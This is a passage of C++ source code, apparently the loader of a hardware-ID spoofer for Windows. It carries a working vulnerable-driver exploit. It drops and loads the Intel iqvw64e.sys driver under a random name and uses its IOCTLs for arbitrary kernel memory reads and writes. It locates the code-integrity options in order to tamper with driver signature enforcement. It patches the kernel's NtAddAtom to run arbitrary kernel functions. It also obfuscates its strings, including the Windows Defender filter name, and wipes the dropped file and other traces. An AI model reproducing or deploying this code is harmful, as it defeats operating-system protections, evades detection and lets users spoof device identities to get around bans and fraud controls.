    uint32_t protocol_cmd_requests;
    uint32_t protocol_cmd_patched;
    uint32_t scsi_ata_patched;
    uint32_t vpd89_patched;
    uint32_t runtime_magic;
    uint32_t runtime_version;
    uint32_t runtime_arch_supported;
    uint32_t runtime_selftest_ok;
    uint32_t runtime_selftest_hook_ok;
    uint32_t runtime_selftest_patch_ok;
    uint32_t runtime_resolver_ok;
    uint32_t runtime_hooks_installed;
    uint32_t runtime_hooks_removed;
    uint32_t runtime_hooks_active;
    uint32_t runtime_patches_applied;
    uint32_t runtime_patches_restored;
    uint32_t runtime_patches_active;
    uint32_t runtime_guard_rejects;
    uint32_t runtime_restore_all_ok;
    uint32_t runtime_last_status;
    uint32_t cpuid_hook_active;
    uint32_t cpuid_requests;
    uint32_t cpuid_patched;
    uint32_t spd_cache_slots;
    uint32_t spd_reads_served;
    uint32_t spd_patched;
    uint32_t proc_features_active;
    uint32_t proc_features_restored;
    uint32_t spaceport_id_entries;
    uint32_t raw_reads_patched;
    uint32_t raw_reads_buffered;
    uint32_t raw_reads_chained;
    uint32_t raw_reads_skipped;
    uint32_t gpt_cache_hits;
    uint32_t ata_wwwn_patched;
    uint32_t nvme_ieee_patched;
    uint32_t gpu_map_entries;
    uint32_t pci_attached;
    uint32_t gpu_vendor_attached;
    uint32_t monitor_attached;
    uint32_t gpu_live_ioctls;
    uint32_t gpu_live_patched;
    uint32_t monitor_ioctls;
    uint32_t monitor_ioctl_patched;
    uint32_t gpu_pnp_ids_patched;
    uint32_t monitor_pnp_ids_patched;
    uint32_t pci_config_reads;
    uint32_t pci_config_patched;
    uint32_t monitor_edid_patched;
    uint32_t gpu_attach_retries;
    uint32_t net_live_active;
    uint32_t net_plan_entries;
    uint32_t net_plan_flags;
    uint32_t net_sites;
    uint32_t net_mac_sites;
    uint32_t net_bt_sites;
    uint32_t net_guid_sites;
    uint32_t net_pnp_sites;
    uint32_t net_restore_writes;
    uint32_t net_failed;
    uint32_t net_scan_blocks;
} OEMCFG_STATS;

#define OEMCFG_IOCTL_GPU_MAP 0x00222018u
#define OEMCFG_GPU_MAP_MAX 192u
#define OEMCFG_GPU_MAP_STR_MAX 127u
#define OEMCFG_GPU_MAP_BUF_SIZE 128u
#define OEMCFG_GPU_MAP_KIND_TEXT 1u
#define OEMCFG_GPU_MAP_KIND_UUID 2u
#define OEMCFG_GPU_MAP_KIND_PCI 3u

typedef struct _OEMCFG_GPU_MAP_ENTRY {
    uint32_t Kind;
    uint32_t OrigLen;
    uint32_t DerivedLen;
    uint8_t Orig[OEMCFG_GPU_MAP_BUF_SIZE];
    uint8_t Derived[OEMCFG_GPU_MAP_BUF_SIZE];
} OEMCFG_GPU_MAP_ENTRY;

typedef struct _OEMCFG_GPU_MAP {
    uint32_t Count;
    uint32_t NvidiaChipId;
    OEMCFG_GPU_MAP_ENTRY Entries[OEMCFG_GPU_MAP_MAX];
} OEMCFG_GPU_MAP;

#define OEMCFG_IOCTL_NET_APPLY    0x0022201Cu
#define OEMCFG_IOCTL_NET_RESTORE  0x00222020u
#define OEMCFG_IOCTL_NET_STATUS   0x00222024u
#define OEMCFG_NET_MAGIC          0x4E455450u
#define OEMCFG_NET_VERSION        1u
#define OEMCFG_NET_MAX_ENTRIES    32u
#define OEMCFG_NET_STR_MAX        96u
#define OEMCFG_NET_KIND_MAC             1u
#define OEMCFG_NET_KIND_BLUETOOTH_RADIO 2u
#define OEMCFG_NET_KIND_GUID            3u
#define OEMCFG_NET_KIND_PNP             4u
#define OEMCFG_NET_PLAN_FLAG_MAC        0x0001u
#define OEMCFG_NET_PLAN_FLAG_BLUETOOTH  0x0002u
#define OEMCFG_NET_PLAN_FLAG_GUID       0x0004u
#define OEMCFG_NET_PLAN_FLAG_PNP        0x0008u
#define OEMCFG_NET_PLAN_FLAG_DRY_RUN    0x0010u
#define OEMCFG_NET_STATUS_MAGIC   0x4E535447u

typedef struct _OEMCFG_NET_PLAN_HEADER {
    uint32_t Magic;
    uint32_t Version;
    uint32_t Flags;
    uint32_t Count;
} OEMCFG_NET_PLAN_HEADER;
typedef struct _OEMCFG_NET_ENTRY {
    uint32_t Kind;
    uint32_t Flags;
    uint8_t Original[OEMCFG_NET_STR_MAX];
    uint8_t Spoof[OEMCFG_NET_STR_MAX];
    uint8_t Guid[16];
    uint8_t OriginalLen;
    uint8_t SpoofLen;
    uint8_t Reserved[6];
} OEMCFG_NET_ENTRY;
typedef struct _OEMCFG_NET_STATUS {
    uint32_t Magic;
    uint32_t Active;
    uint32_t PlanEntries;
    uint32_t PlanFlags;
    uint32_t Sites;
    uint32_t MacSites;
    uint32_t BluetoothSites;
    uint32_t GuidSites;
    uint32_t PnpSites;
    uint32_t RestoreWrites;
    uint32_t Failed;
    uint32_t ScanBlocks;
} OEMCFG_NET_STATUS;

typedef struct _COPY_MEMORY_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t source;
    uint64_t destination;
    uint64_t length;
} COPY_MEMORY_BUFFER_INFO;

typedef struct _GET_PHYS_ADDRESS_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t return_physical_address;
    uint64_t address_to_translate;
} GET_PHYS_ADDRESS_BUFFER_INFO;

typedef struct _MAP_IO_SPACE_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t return_value;
    uint64_t return_virtual_address;
    uint64_t physical_address_to_map;
    uint32_t size;
} MAP_IO_SPACE_BUFFER_INFO;

typedef struct _UNMAP_IO_SPACE_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved1;
    uint64_t reserved2;
    uint64_t virt_address;
    uint64_t reserved3;
    uint32_t number_of_bytes;
} UNMAP_IO_SPACE_BUFFER_INFO;

typedef struct _RTL_PROCESS_MODULE_INFORMATION {
    HANDLE Section;
    PVOID MappedBase;
    PVOID ImageBase;
    ULONG ImageSize;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR FullPathName[256];
} RTL_PROCESS_MODULE_INFORMATION, *PRTL_PROCESS_MODULE_INFORMATION;

typedef struct _RTL_PROCESS_MODULES {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION Modules[1];
} RTL_PROCESS_MODULES, *PRTL_PROCESS_MODULES;

static HANDLE g_vulnDevice = INVALID_HANDLE_VALUE;
static NtLoadDriverFn g_NtLoadDriver = nullptr;
static NtUnloadDriverFn g_NtUnloadDriver = nullptr;
static NtQuerySystemInformationFn g_NtQuerySystemInformation = nullptr;
static RtlGetVersionFn g_RtlGetVersion = nullptr;
static RtlAdjustPrivilegeFn g_RtlAdjustPrivilege = nullptr;

static void LogLine(const std::wstring&) { }
static std::wstring RandomHex(size_t count) {
    LARGE_INTEGER q{};
    QueryPerformanceCounter(&q);
    uint64_t x = (uint64_t)q.QuadPart ^ ((uint64_t)GetCurrentProcessId() << 32) ^ (uint64_t)GetTickCount64();
    static const wchar_t* hex = L"0123456789abcdef";
    std::wstring out;
    out.reserve(count);
    for (size_t i = 0; i < count; ++i) {
        x ^= x << 13; x ^= x >> 7; x ^= x << 17;
        out.push_back(hex[x & 0xF]);
    }
    return out;
}
static bool DecodeBlob(const unsigned char* enc, unsigned size, std::vector<uint8_t>& out) {
    out.resize(size);
    for (unsigned i = 0; i < size; ++i) {
        uint8_t key = (uint8_t)(0x5A + (uint64_t)i * 0x9D);
        out[i] = (uint8_t)(enc[i] ^ key);
    }
    return size > 0;
}

static void InitLoaderStrings() {
    g_seedRegPath = WDec(kEncSeedRegPath, sizeof(kEncSeedRegPath));
    g_oldFilterRegPath = WDec(kEncOldFilterRegPath, sizeof(kEncOldFilterRegPath));
    g_legacySeedKey = WDec(kEncLegacySeedKey, sizeof(kEncLegacySeedKey));
    g_vulnDevicePath = WDec(kEncVulnDevicePath, sizeof(kEncVulnDevicePath));
    g_servicesPrefix = WDec(kEncServicesPrefix, sizeof(kEncServicesPrefix));
    g_nativeServicesPrefix = WDec(kEncNativeServicesPrefix, sizeof(kEncNativeServicesPrefix));
    g_loaderLogPath = WDec(kEncLoaderLogPath, sizeof(kEncLoaderLogPath));
    g_ntosName = WDec(kEncNtosName, sizeof(kEncNtosName));
    g_ciName = WDec(kEncCiName, sizeof(kEncCiName));
    g_wdFilterName = WDec(kEncWdFilterName, sizeof(kEncWdFilterName));
    g_cmdTestTraces = WDec(kEncCmdTestTraces, sizeof(kEncCmdTestTraces));
    g_sNtLoadDriver = ADec(kEncANtLoadDriver, sizeof(kEncANtLoadDriver));
    g_sNtUnloadDriver = ADec(kEncANtUnloadDriver, sizeof(kEncANtUnloadDriver));
    g_sNtQuerySystemInformation = ADec(kEncANtQuerySystemInformation, sizeof(kEncANtQuerySystemInformation));
    g_sRtlGetVersion = ADec(kEncARtlGetVersion, sizeof(kEncARtlGetVersion));
    g_sRtlAdjustPrivilege = ADec(kEncARtlAdjustPrivilege, sizeof(kEncARtlAdjustPrivilege));
    g_sNtAddAtom = ADec(kEncANtAddAtom, sizeof(kEncANtAddAtom));
    g_sExAcquire = ADec(kEncAExAcquireResourceExclusiveLite, sizeof(kEncAExAcquireResourceExclusiveLite));
    g_sExRelease = ADec(kEncAExReleaseResourceLite, sizeof(kEncAExReleaseResourceLite));
    g_sRtlLookup = ADec(kEncARtlLookupElementGenericTableAvl, sizeof(kEncARtlLookupElementGenericTableAvl));
    g_sRtlDelete = ADec(kEncARtlDeleteElementGenericTableAvl, sizeof(kEncARtlDeleteElementGenericTableAvl));
    g_sExFreePool = ADec(kEncAExFreePool, sizeof(kEncAExFreePool));
    g_sExAllocPoolWithTag = ADec(kEncAExAllocatePoolWithTag, sizeof(kEncAExAllocatePoolWithTag));
    g_sExFreePoolWithTag = ADec(kEncAExFreePoolWithTag, sizeof(kEncAExFreePoolWithTag));
    g_sIoCreateDriver = ADec(kEncAIoCreateDriver, sizeof(kEncAIoCreateDriver));
    g_sKwctl = ADec(kEncAKwctl, sizeof(kEncAKwctl));
    g_netPlanPath = WDec(kEncNetPlanPath, sizeof(kEncNetPlanPath));
}

static bool EnablePrivilege(const wchar_t* name) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) return false;
    LUID luid{};
    bool ok = false;
    if (LookupPrivilegeValueW(nullptr, name, &luid)) {
        TOKEN_PRIVILEGES tp{};
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr) && GetLastError() == ERROR_SUCCESS;
    }
    CloseHandle(token);
    return ok;
}

static void InitNtdll() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) ntdll = LoadLibraryW(L"ntdll.dll");
    g_NtLoadDriver = (NtLoadDriverFn)GetProcAddress(ntdll, g_sNtLoadDriver.c_str());
    g_NtUnloadDriver = (NtUnloadDriverFn)GetProcAddress(ntdll, g_sNtUnloadDriver.c_str());
    g_NtQuerySystemInformation = (NtQuerySystemInformationFn)GetProcAddress(ntdll, g_sNtQuerySystemInformation.c_str());
    g_RtlGetVersion = (RtlGetVersionFn)GetProcAddress(ntdll, g_sRtlGetVersion.c_str());
    g_RtlAdjustPrivilege = (RtlAdjustPrivilegeFn)GetProcAddress(ntdll, g_sRtlAdjustPrivilege.c_str());
}

static bool RegSetDword(HKEY root, const wchar_t* subkey, const wchar_t* name, DWORD value) {
    HKEY key = nullptr;
    if (RegCreateKeyExW(root, subkey, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS) return false;
    LONG rc = RegSetValueExW(key, name, 0, REG_DWORD, (const BYTE*)&value, sizeof(value));
    RegCloseKey(key);
    return rc == ERROR_SUCCESS;
}

static bool RegSetString(HKEY root, const wchar_t* subkey, const wchar_t* name, const std::wstring& value) {
    HKEY key = nullptr;
    if (RegCreateKeyExW(root, subkey, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS) return false;
    LONG rc = RegSetValueExW(key, name, 0, REG_SZ, (const BYTE*)value.c_str(),
                             (DWORD)((value.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(key);
    return rc == ERROR_SUCCESS;
}

static bool RegGetString(HKEY root, const wchar_t* subkey, const wchar_t* name, std::wstring* out) {
    if (!out) return false;
    out->clear();
    HKEY key = nullptr;
    if (RegOpenKeyExW(root, subkey, 0, KEY_QUERY_VALUE, &key) != ERROR_SUCCESS) return false;
    DWORD type = 0, size = 0;
    LONG rc = RegQueryValueExW(key, name, nullptr, &type, nullptr, &size);
    if (rc != ERROR_SUCCESS || type != REG_SZ || size < sizeof(wchar_t) || size > 4096) {
        RegCloseKey(key);
        return false;
    }
    std::vector<wchar_t> buf(size / sizeof(wchar_t) + 1, 0);
    rc = RegQueryValueExW(key, name, nullptr, &type, (LPBYTE)buf.data(), &size);
    RegCloseKey(key);
    if (rc != ERROR_SUCCESS || type != REG_SZ) return false;
    buf.back() = 0;
    *out = buf.data();
    while (!out->empty() && out->back() == 0) out->pop_back();
    return !out->empty();
}

static bool DeleteRegTree(HKEY root, const wchar_t* subkey) {
    return RegDeleteTreeW(root, subkey) == ERROR_SUCCESS;
}

static bool DeleteRegValue(HKEY root, const wchar_t* subkey, const wchar_t* name) {
    HKEY key = nullptr;
    if (RegOpenKeyExW(root, subkey, 0, KEY_SET_VALUE, &key) != ERROR_SUCCESS) return false;
    LONG rc = RegDeleteValueW(key, name);
    RegCloseKey(key);
    return rc == ERROR_SUCCESS;
}

static bool RegGetDword(HKEY root, const wchar_t* subkey, const wchar_t* name, DWORD* out) {
    HKEY key = nullptr;
    if (RegOpenKeyExW(root, subkey, 0, KEY_QUERY_VALUE, &key) != ERROR_SUCCESS) return false;
    DWORD type = 0, size = sizeof(DWORD);
    LONG rc = RegQueryValueExW(key, name, nullptr, &type, (LPBYTE)out, &size);
    RegCloseKey(key);
    return rc == ERROR_SUCCESS && type == REG_DWORD && size == sizeof(DWORD);
}

static bool WriteServiceKey(const wchar_t* serviceRegPath, const std::wstring& imagePath) {
    HKEY key = nullptr;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, serviceRegPath, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS)
        return false;
    std::wstring npath = L"\\??\\" + imagePath;
    bool ok = true;
    ok &= RegSetValueExW(key, WDec(kEncImagePath, sizeof(kEncImagePath)).c_str(), 0, REG_EXPAND_SZ, (const BYTE*)npath.c_str(),
                         (DWORD)((npath.size() + 1) * sizeof(wchar_t))) == ERROR_SUCCESS;
    DWORD type = 1;
    ok &= RegSetValueExW(key, WDec(kEncRegType, sizeof(kEncRegType)).c_str(), 0, REG_DWORD, (const BYTE*)&type, sizeof(type)) == ERROR_SUCCESS;
    DWORD start = 3; // SERVICE_DEMAND_START
    ok &= RegSetValueExW(key, WDec(kEncRegStart, sizeof(kEncRegStart)).c_str(), 0, REG_DWORD, (const BYTE*)&start, sizeof(start)) == ERROR_SUCCESS;
    RegCloseKey(key);
    return ok;
}

static std::wstring FullPathOf(const std::wstring& path) {
    wchar_t buf[MAX_PATH * 4];
    DWORD n = GetFullPathNameW(path.c_str(), (DWORD)(sizeof(buf) / sizeof(buf[0])), buf, nullptr);
    if (n == 0 || n >= (DWORD)(sizeof(buf) / sizeof(buf[0]))) return path;
    return std::wstring(buf, n);
}

static std::wstring FileNameOf(const std::wstring& path) {
    size_t pos = path.find_last_of(L"\\/");
    return pos == std::wstring::npos ? path : path.substr(pos + 1);
}

// ---------------------------------------------------------------------------
// Intel vulnerable driver transport (iqvw64e.sys -> \\.\Nal)
// ---------------------------------------------------------------------------

static bool OpenVulnDevice() {
    g_vulnDevice = CreateFileW(g_vulnDevicePath.c_str(), GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    return g_vulnDevice != INVALID_HANDLE_VALUE && g_vulnDevice != nullptr;
}

static bool LoadVulnDriver(const std::vector<uint8_t>& raw, std::wstring* err) {
    if (raw.empty()) { *err = L"embedded payload empty"; return false; }
    if (OpenVulnDevice()) return true;
    if (!EnablePrivilege(SE_DEBUG_NAME) || !EnablePrivilege(SE_LOAD_DRIVER_NAME)) {
        *err = L"failed to enable privileges";
        return false;
    }
    wchar_t tmpDir[MAX_PATH]{};
    if (!GetTempPathW(MAX_PATH, tmpDir)) { *err = L"GetTempPathW failed"; return false; }
    g_vulnServiceName = RandomHex(16);
    g_vulnTempPath = std::wstring(tmpDir) + g_vulnServiceName;
    g_vulnRawSize = raw.size();
    HANDLE hf = CreateFileW(g_vulnTempPath.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                            FILE_ATTRIBUTE_TEMPORARY, nullptr);
    if (hf == INVALID_HANDLE_VALUE || !hf) { *err = L"failed to create temp file"; g_vulnTempPath.clear(); g_vulnServiceName.clear(); return false; }
    DWORD written = 0;
    BOOL wok = WriteFile(hf, raw.data(), (DWORD)raw.size(), &written, nullptr);
    CloseHandle(hf);
    if (!wok || written != raw.size()) { DeleteFileW(g_vulnTempPath.c_str()); g_vulnTempPath.clear(); g_vulnServiceName.clear(); *err = L"failed to write temp file"; return false; }
    g_vulnServiceRegPath = g_servicesPrefix + g_vulnServiceName;
    if (!WriteServiceKey(g_vulnServiceRegPath.c_str(), g_vulnTempPath)) {
        DeleteFileW(g_vulnTempPath.c_str()); g_vulnTempPath.clear();
        *err = L"failed to create service key";
        return false;
    }
    std::wstring regPath = g_nativeServicesPrefix + g_vulnServiceName;
    UNICODE_STRING us{};
    RtlInitUnicodeString(&us, regPath.c_str());
    NTSTATUS st = g_NtLoadDriver(&us);
    if (!NT_SUCCESS(st)) {
        DeleteRegTree(HKEY_LOCAL_MACHINE, g_vulnServiceRegPath.c_str());
        DeleteFileW(g_vulnTempPath.c_str()); g_vulnTempPath.clear();
        wchar_t msg[160];
        swprintf(msg, 160, L"load failed status=0x%08X", (unsigned)st);
        *err = msg;
        if (st == STATUS_IMAGE_CERT_REVOKED)
            *err += L" (blocked by driver policy)";
        return false;
    }
    if (!OpenVulnDevice()) {
        *err = L"payload loaded but device did not open";
        g_NtUnloadDriver(&us);
        DeleteRegTree(HKEY_LOCAL_MACHINE, g_vulnServiceRegPath.c_str());
        DeleteFileW(g_vulnTempPath.c_str()); g_vulnTempPath.clear();
        return false;
    }
    CleanDriverTraces(raw);
    return true;
}

static void UnloadVulnDriver() {
    if (g_vulnDevice != INVALID_HANDLE_VALUE && g_vulnDevice != nullptr) {
        CloseHandle(g_vulnDevice);
        g_vulnDevice = INVALID_HANDLE_VALUE;
    }
    if (!g_vulnServiceName.empty() && g_NtUnloadDriver) {
        std::wstring regPath = g_nativeServicesPrefix + g_vulnServiceName;
        UNICODE_STRING us{};
        RtlInitUnicodeString(&us, regPath.c_str());
        g_NtUnloadDriver(&us);
        DeleteRegTree(HKEY_LOCAL_MACHINE, g_vulnServiceRegPath.c_str());
    }
    if (!g_vulnTempPath.empty()) {
        HANDLE h = CreateFileW(g_vulnTempPath.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h != INVALID_HANDLE_VALUE && h) {
            std::vector<uint8_t> fill(65536, 0);
            DWORD wr = 0;
            size_t total = g_vulnRawSize + 4096;
            for (size_t off = 0; off < total; off += fill.size()) {
                size_t chunk = total - off < fill.size() ? total - off : fill.size();
                WriteFile(h, fill.data(), (DWORD)chunk, &wr, nullptr);
            }
            CloseHandle(h);
        }
        DeleteFileW(g_vulnTempPath.c_str());
        g_vulnTempPath.clear();
    }
    g_vulnRawSize = 0;
    g_vulnServiceName.clear();
    g_vulnServiceRegPath.clear();
}

static bool VulnIoctl(void* buf, DWORD size) {
    DWORD ret = 0;
    return DeviceIoControl(g_vulnDevice, IOCTL_IQVW64E, buf, size, nullptr, 0, &ret, nullptr) != FALSE;
}

static bool ReadKernel(uint64_t address, void* buffer, uint64_t length) {
    if (!address || !buffer || !length) return false;
    COPY_MEMORY_BUFFER_INFO info{};
    info.case_number = 0x33;
    info.source = address;
    info.destination = (uint64_t)(uintptr_t)buffer;
    info.length = length;
    return VulnIoctl(&info, sizeof(info));
}

static bool WriteKernel(uint64_t address, const void* buffer, uint64_t length) {
    if (!address || !buffer || !length) return false;
    COPY_MEMORY_BUFFER_INFO info{};
    info.case_number = 0x33;
    info.source = (uint64_t)(uintptr_t)buffer;
    info.destination = address;
    info.length = length;
    return VulnIoctl(&info, sizeof(info));
}

static bool GetPhysicalAddress(uint64_t address, uint64_t* outPhys) {
    if (!address || !outPhys) return false;
    GET_PHYS_ADDRESS_BUFFER_INFO info{};
    info.case_number = 0x25;
    info.address_to_translate = address;
    if (!VulnIoctl(&info, sizeof(info))) return false;
    *outPhys = info.return_physical_address;
    return info.return_physical_address != 0;
}

static uint64_t MapIoSpace(uint64_t phys, uint32_t size) {
    MAP_IO_SPACE_BUFFER_INFO info{};
    info.case_number = 0x19;
    info.physical_address_to_map = phys;
    info.size = size;
    if (!VulnIoctl(&info, sizeof(info))) return 0;
    return info.return_virtual_address;
}

static bool UnmapIoSpace(uint64_t virt, uint32_t size) {
    UNMAP_IO_SPACE_BUFFER_INFO info{};
    info.case_number = 0x1A;
    info.virt_address = virt;
    info.number_of_bytes = size;
    return VulnIoctl(&info, sizeof(info));
}

static bool WriteKernelRo(uint64_t address, const void* buffer, uint32_t size) {
    uint64_t phys = 0;
    if (!GetPhysicalAddress(address, &phys)) return false;
    uint64_t mapped = MapIoSpace(phys, size);
    if (!mapped) return false;
    bool ok = WriteKernel(mapped, buffer, size);
    UnmapIoSpace(mapped, size);
    return ok;
}

static uint64_t GetModuleInfo(const wchar_t* leafName, uint64_t* outSize) {
    if (outSize) *outSize = 0;
    ULONG len = 0;
    g_NtQuerySystemInformation(11 /*SystemModuleInformation*/, nullptr, 0, &len);
    if (!len) return 0;
    std::vector<BYTE> buf(len + 0x1000);
    ULONG ret = 0;
    NTSTATUS st = g_NtQuerySystemInformation(11, buf.data(), (ULONG)buf.size(), &ret);
    if (!NT_SUCCESS(st)) return 0;
    auto* modules = (RTL_PROCESS_MODULES*)buf.data();
    for (ULONG i = 0; i < modules->NumberOfModules; ++i) {
        const char* full = (const char*)modules->Modules[i].FullPathName;
        // ASCII path from kernel; compare leaf case-insensitively.
        std::wstring wpath;
        for (const unsigned char* p = (const unsigned char*)full; *p; ++p) wpath.push_back((wchar_t)*p);
        size_t pos = wpath.find_last_of(L"\\/");
        std::wstring leaf = pos == std::wstring::npos ? wpath : wpath.substr(pos + 1);
        if (_wcsicmp(leaf.c_str(), leafName) == 0) {
            if (outSize) *outSize = modules->Modules[i].ImageSize;
            return (uint64_t)(uintptr_t)modules->Modules[i].ImageBase;
        }
    }
    return 0;
}
static uint64_t GetModuleBase(const wchar_t* leafName) { return GetModuleInfo(leafName, nullptr); }

typedef struct _CI_SECTION_INFO {
    uint64_t base = 0;
    uint32_t rva = 0;
    uint32_t vsize = 0;
    uint32_t rawsize = 0;
    bool found = false;
} CI_SECTION_INFO;

static bool ParseCiPolicySection(uint64_t ciBase, CI_SECTION_INFO* out) {
    BYTE dos[0x40];
    if (!ReadKernel(ciBase, dos, sizeof(dos))) return false;
    auto* dosHdr = (IMAGE_DOS_HEADER*)dos;
    if (dosHdr->e_magic != IMAGE_DOS_SIGNATURE) return false;
    IMAGE_NT_HEADERS64 nt{};
    if (!ReadKernel(ciBase + (uint32_t)dosHdr->e_lfanew, &nt, sizeof(nt))) return false;
    if (nt.Signature != IMAGE_NT_SIGNATURE || nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    WORD nsec = nt.FileHeader.NumberOfSections;
    if (!nsec || nsec > 96) return false;
    std::vector<IMAGE_SECTION_HEADER> secs(nsec);
    uint64_t secAddr = ciBase + (uint32_t)dosHdr->e_lfanew + sizeof(DWORD) + sizeof(IMAGE_FILE_HEADER) +
                       nt.FileHeader.SizeOfOptionalHeader;
    if (!ReadKernel(secAddr, secs.data(), (uint64_t)nsec * sizeof(IMAGE_SECTION_HEADER))) return false;
    out->base = ciBase;
    for (WORD i = 0; i < nsec; ++i) {
        char name[9]{};
        memcpy(name, secs[i].Name, 8);
        if (strcmp(name, "CiPolicy") == 0) {
            out->rva = secs[i].VirtualAddress;
            out->vsize = secs[i].Misc.VirtualSize;
            out->rawsize = secs[i].SizeOfRawData;
            out->found = true;
            return true;
        }
    }
    return false;
}

typedef struct _CI_OPTIONS_INFO {
    uint64_t address = 0;
    uint32_t offset = 0;
    uint32_t value = 0;
    CI_SECTION_INFO sec;
} CI_OPTIONS_INFO;

static bool FindCiOptions(CI_OPTIONS_INFO* out) {
    uint64_t ciBase = GetModuleBase(g_ciName.c_str());
    if (!ciBase) return false;
    CI_SECTION_INFO sec;
    if (!ParseCiPolicySection(ciBase, &sec)) return false;

    RTL_OSVERSIONINFOW osvi{};
    osvi.dwOSVersionInfoSize = sizeof(osvi);
    if (g_RtlGetVersion) g_RtlGetVersion(&osvi);
    DWORD build = osvi.dwBuildNumber;

    // g_CiOptions lives in the CiPolicy section: +0x8 on build >= 26100
    // (26H1/24H2 servicing) and +0x4 on older builds. Try preferred first,
    // then the other if the preferred value is not a plausible DSE mask.
    uint32_t candidates[2] = { build >= 26100 ? 8u : 4u, build >= 26100 ? 4u : 8u };
    for (uint32_t off : candidates) {
        if (off + 4 > sec.vsize && sec.vsize != 0) continue;
        uint32_t v = 0;
        if (!ReadKernel(ciBase + sec.rva + off, &v, sizeof(v))) continue;
        if ((v & 0x6u) == 0x6u && v < 0x01000000u) {
            out->address = ciBase + sec.rva + off;
            out->offset = off;
            out->value = v;
            out->sec = sec;
            return true;
        }
    }
    return false;
}

// ---------------------------------------------------------------------------
// Filter driver lifecycle
// ---------------------------------------------------------------------------

static uint64_t GetKernelExport(uint64_t modBase, const char* funcName) {
    if (!modBase || !funcName) return 0;
    IMAGE_DOS_HEADER dos{};
    if (!ReadKernel(modBase, &dos, sizeof(dos)) || dos.e_magic != IMAGE_DOS_SIGNATURE) return 0;
    IMAGE_NT_HEADERS64 nt{};
    if (!ReadKernel(modBase + dos.e_lfanew, &nt, sizeof(nt)) || nt.Signature != IMAGE_NT_SIGNATURE) return 0;
    DWORD expRva = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    DWORD expSize = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    if (!expRva || !expSize || expSize > 0x400000) return 0;
    std::vector<BYTE> dir(expSize);
    if (!ReadKernel(modBase + expRva, dir.data(), expSize)) return 0;
    auto* ed = (IMAGE_EXPORT_DIRECTORY*)dir.data();
    auto inRange = [&](DWORD rva, size_t len) {
        return rva >= expRva && (size_t)(rva - expRva) + len <= expSize;
    };
    if (!inRange(ed->AddressOfNames, 4) || !inRange(ed->AddressOfNameOrdinals, 2) || !inRange(ed->AddressOfFunctions, 4)) return 0;
    auto* names = (DWORD*)(dir.data() + (ed->AddressOfNames - expRva));
    auto* ords = (WORD*)(dir.data() + (ed->AddressOfNameOrdinals - expRva));
    auto* funcs = (DWORD*)(dir.data() + (ed->AddressOfFunctions - expRva));
    for (DWORD i = 0; i < ed->NumberOfNames; ++i) {
        DWORD nameRva = names[i];
        if (!inRange(nameRva, 2)) continue;
        const char* nm = (const char*)(dir.data() + (nameRva - expRva));
        size_t maxLen = expSize - (nameRva - expRva);
        bool match = false;
        for (size_t k = 0; k < maxLen && funcName[k]; ++k) {
            if (nm[k] != funcName[k]) break;
            if (funcName[k + 1] == 0) { match = true; break; }
        }
        if (!match) continue;
        WORD ord = ords[i];
        if (ord >= ed->NumberOfFunctions) return 0;
        DWORD fnRva = funcs[ord];
        if (!fnRva || (fnRva >= expRva && fnRva < expRva + expSize)) return 0;
        return modBase + fnRva;
    }
    return 0;
}

static uint64_t CallKernelFunction(uint64_t target, uint64_t a1, uint64_t a2, uint64_t a3, uint64_t a4) {
    if (!target) return 0;
    static uint64_t ntBase = 0;
    static uint64_t kernelNtAddAtom = 0;
    static uint64_t userNtAddAtom = 0;
    if (!ntBase) {
        ntBase = GetModuleBase(g_ntosName.c_str());
        kernelNtAddAtom = GetKernelExport(ntBase, g_sNtAddAtom.c_str());
        HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
        if (!ntdll) ntdll = LoadLibraryW(L"ntdll.dll");
        userNtAddAtom = (uint64_t)(uintptr_t)GetProcAddress(ntdll, g_sNtAddAtom.c_str());
    }
    if (!kernelNtAddAtom || !userNtAddAtom) return 0;
    BYTE original[12]{};
    if (!ReadKernel(kernelNtAddAtom, original, sizeof(original))) return 0;
    BYTE injected[12] = { 0x48, 0xB8, 0, 0, 0, 0, 0, 0, 0, 0, 0xFF, 0xE0 };
    memcpy(injected + 2, &target, sizeof(target));
    if (!WriteKernelRo(kernelNtAddAtom, injected, sizeof(injected))) return 0;
    typedef uint64_t (__fastcall *KernelCallFn)(uint64_t, uint64_t, uint64_t, uint64_t);
    uint64_t result = ((KernelCallFn)(uintptr_t)userNtAddAtom)(a1, a2, a3, a4);
    WriteKernelRo(kernelNtAddAtom, original, sizeof(original));
    return result;
}


// ---------------------------------------------------------------------------
// Kernel driver trace cleanup
// ---------------------------------------------------------------------------
typedef struct _TRACE_SYSTEM_HANDLE_ENTRY {
    PVOID Object;
    HANDLE UniqueProcessId;
    HANDLE HandleValue;
    ULONG GrantedAccess;
